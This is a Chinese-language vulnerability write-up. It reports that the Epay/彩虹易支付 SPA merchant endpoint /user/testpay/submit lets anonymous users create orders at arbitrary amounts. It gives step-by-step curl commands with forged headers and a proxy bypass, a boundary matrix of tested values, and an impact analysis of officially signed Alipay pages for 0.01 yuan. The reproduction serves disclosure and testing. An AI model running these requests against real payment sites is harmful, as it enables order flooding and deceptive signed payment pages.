# Epay/秋风支付 SPA：/user/testpay/submit 下单金额无服务端校验

## 1. 前置条件

- 目标为 Epay / 彩虹易支付系 **Vue3 SPA 商户端**：`GET /user/` 返回 `<div id="app">` + `/static/assets/index-<hash>.js`。
- 零账号 / 零 Cookie / 零 Authorization。
- **必须直连**：`curl -sk --noproxy '*'`。走平台代理会 TLS EOF 或改写响应体，是最常见的全阴性假结论来源。
- 串行 ≥3.5s，桌面 Chrome UA。请求头 `X-Requested-With: XMLHttpRequest` / `Referer` / `Origin` 可任意伪造，不构成任何门槛。
- 口径纠正（同族实测）：真实落库端点是 `/user/testpay/submit`，**不是** `/user/ajax.php?act=testpay`（后者在该 SPA 分支返回 `{"code":404,"msg":"page not found"}`）；`init` 下发的 `trade_no` 只是占位，真正入账主键由 `submit` 现生成。

## 2. 复现（三发闭环）

### B1 · 零会话取令牌 + 记基线

```bash
H='https://<epay-spa-host>'; UA='Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -c ck.txt \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/user/test" -H "Origin: $H" \
  "$H/user/testpay/init"
```

响应（200 / 280B）：

```json
{"code":200,"msg":"ok","data":{
  "csrf_token":"<32hex>","trade_no":"20261112194702459",
  "money":1,
  "paytype":[{"id":1,"name":"alipay"},{"id":2,"name":"wxpay"}],
  "captcha_open":0,"sitename":"..."}}
```

记下三点：服务端自己下发的**建议金额是 1**、`captcha_open=0`（无验证码闸门）、`csrf_token` 零会话免费领取。

### B2 · 只改 money 一个变量

```bash
curl -sk --noproxy '*' -A "$UA" -b ck.txt -c ck.txt \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/user/test" -H "Origin: $H" \
  --data "money=0.01&typeid=1&csrf_token=<32hex>" \
  "$H/user/testpay/submit"
```

响应（200 / 96B）：

```json
{"code":200,"msg":"ok","data":{"url":"/payment/submit?typeid=1&trade_no=2026111219470774160"}}
```

判据：返回的 `trade_no` 与 B1 的占位号**不同**（证明真建单了），且服务端对 0.01 这个金额没有任何异议、没有下限告警、没有回退成建议值。

### B3 · 决定性命中：金额被平台私钥签进官方表单

```bash
curl -sk --noproxy '*' -A "$UA" "$H/payment/submit?typeid=1&trade_no=2026111219470774160" -o pay.html
```

页面为「跳转中」的 `alipaysubmit` 自动提交表单（200 / 3518B）。把 `biz_content` 从 HTML 实体还原：

```json
{"out_trade_no":"2026111219470774160",
 "total_amount":0.01,
 "subject":"支付测试",
 "time_expire":"...",
 "business_params":{"mc_create_trade_ip":"<执行机出口IP>"},
 "product_code":"FAST_INSTANT_TRADE_PAY"}
```

同页含 `app_id=<平台真实 app_id>`、`sign_type=RSA2`、`method=alipay.trade.page.pay`、`sign=<平台私钥现签>`、`alipay_sdk=alipay-sdk-PHP-4.11.14.ALL`。

**因果链**：请求参数 `money` → 订单写入 → 直接拼入签名 `biz_content`，中间无任何服务端校验点。

## 3. 边界矩阵（单变量差分，每值 1 发）

| money 取值 | 结果 |
|---|---|
| `-1` | HTTP 200 / 36B `{"code":400,"msg":"金额不合法"}`，未建单 |
| `0` | 同上，未建单 |
| `1e9` | 同上，未建单 |
| `0.001` | 建单成功 |
| `999999` | 建单成功（**无上限闸**） |
| `0.0000000001` | 建单成功；在签名表单里 `total_amount` 归一为 **0** |

结论：校验只挡住了「非正数」与「科学计数法形式的字符串」，**下限、上限、精度都没有**。

## 4. 判据

成立：

- 零 Cookie 拿到 csrf 且 `captcha_open=0`；
- `submit` 返回**新**的 19 位 trade_no（≠ init 占位号）；
- `/payment/submit` 渲染出的 `total_amount` 与请求值逐字符一致，且 `sign` 是平台私钥现签。

不成立：

- `submit` 回的错误/回退金额等于建议值 → 服务端有定价覆盖，本条推翻；
- `total_amount` 与请求值不一致 → 采信结论推翻；
- B3 返回登录页 / 404 → 打到了非 SPA 变体或走错端点。

## 5. 影响与边界

1. **订单库完整性**：任意匿名者可按自选金额向订单表灌单（下限未设，0.001 乃至 `1e-10` 均可）。
2. **平台官方凭证伪造面**：生成的支付页带平台真实 app_id 与有效 RSA2 签名、域名亦为平台自有域名，验签与视觉上无法与正常订单区分，可用于「官方收款页只收 0.01 元」一类欺骗，或制作对账/纠纷材料。
3. **资金仍进平台商户账户**：匿名者不能直接取财，故定 high 而非 critical。
4. **落点商户为上游固定测试商户**（`$conf['test_pay_uid']`）。本轮未用非 testpay 自有单做对照坐实，该归属约束标 **inferred**，即未观察到污染真实商户的对外订单流。

## 6. 常见失败原因

1. 走了代理：TLS EOF / CONNECT 502 / 响应体被改写 → 全阴性。
2. 用 `/user/ajax.php?act=testpay`：该 SPA 分支无此 act，回 404。
3. 拿了 init 的 `trade_no` 去查支付页：那是占位号，必须用 submit 返回的新单号。
4. 不带 `csrf_token` 或 csrf 与 PHPSESSID 不同源：会卡在会话校验，误判成「有校验」。
5. 间隔太短触发限流 → 穿插失败，矩阵会读出矛盾的「合法/不合法」。